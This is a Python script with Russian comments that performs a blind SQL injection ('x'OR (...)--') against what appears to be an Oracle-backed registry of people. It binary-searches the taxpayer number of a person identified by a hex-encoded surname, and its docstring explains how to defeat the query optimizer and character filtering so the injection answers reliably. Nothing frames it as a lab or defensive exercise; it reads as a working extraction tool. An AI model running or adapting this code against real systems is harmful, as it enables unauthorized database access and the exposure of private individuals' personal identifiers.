"""Двоичный поиск УНП строки реестра по hex-фрагменту ФИО.

Кириллица через канал не идёт, фамилия ищется по hex байтов cp1251:
`INSTR(RAWTOHEX(FULL_NAME),'<hex>')`.

Диапазон по УНП в обычном виде (`UNP BETWEEN ...`) оптимизатор уводит в
индекс, условие по имени отсекает первые строки выборки, и ответ всегда
ложный. Конкатенация `UNP||' '` лишает предикат индексности — план
вынужденно становится полным просмотром, и условие отвечает честно:
«есть ли строка с такой фамилией и УНП не больше V».

    python3 tools/grp/find_unp.py CCE8F1F2E5F7EAEE
"""
import os
import sys
import time

sys.path.insert(0, os.path.dirname(os.path.abspath(__file__)))
from agg import raw_condition  # noqa: E402


def probe_upto(hex_prefix, bound, timeout=240):
    """Есть ли строка с фамилией и УНП <= bound."""
    cond = ("UNP||' ' BETWEEN '%s ' AND '999999999 ' "
            "AND INSTR(RAWTOHEX(FULL_NAME),'%s')" % (bound, hex_prefix))
    payload = "x'OR (%s)--" % cond
    if len(payload.encode('utf-8')) > 99:
        raise ValueError('условие длиннее лимита: %d' % len(payload))
    ok, n, elapsed = raw_condition(cond, timeout=timeout)
    return ok, elapsed


def main():
    hex_prefix = sys.argv[1] if len(sys.argv) > 1 else 'CCE8F1F2E5F7EAEE'
    lo, hi = '000000000', '999999999'
    t0 = time.time()
    step = 0
    while lo < hi:
        mid = '%09d' % ((int(lo) + int(hi)) // 2)
        ok, elapsed = probe_upto(hex_prefix, mid)
        step += 1
        print('[%2d] верхняя граница %s → %-4s (%.1fs)  всего %.0fs'
              % (step, mid, 'есть' if ok else 'нет', elapsed, time.time() - t0),
              flush=True)
        if ok:
            hi = mid
        else:
            lo = '%09d' % (int(mid) + 1)
    print('минимальный УНП = %s  (шагов %d, %.0f с)' % (lo, step, time.time() - t0))


if __name__ == '__main__':
    main()
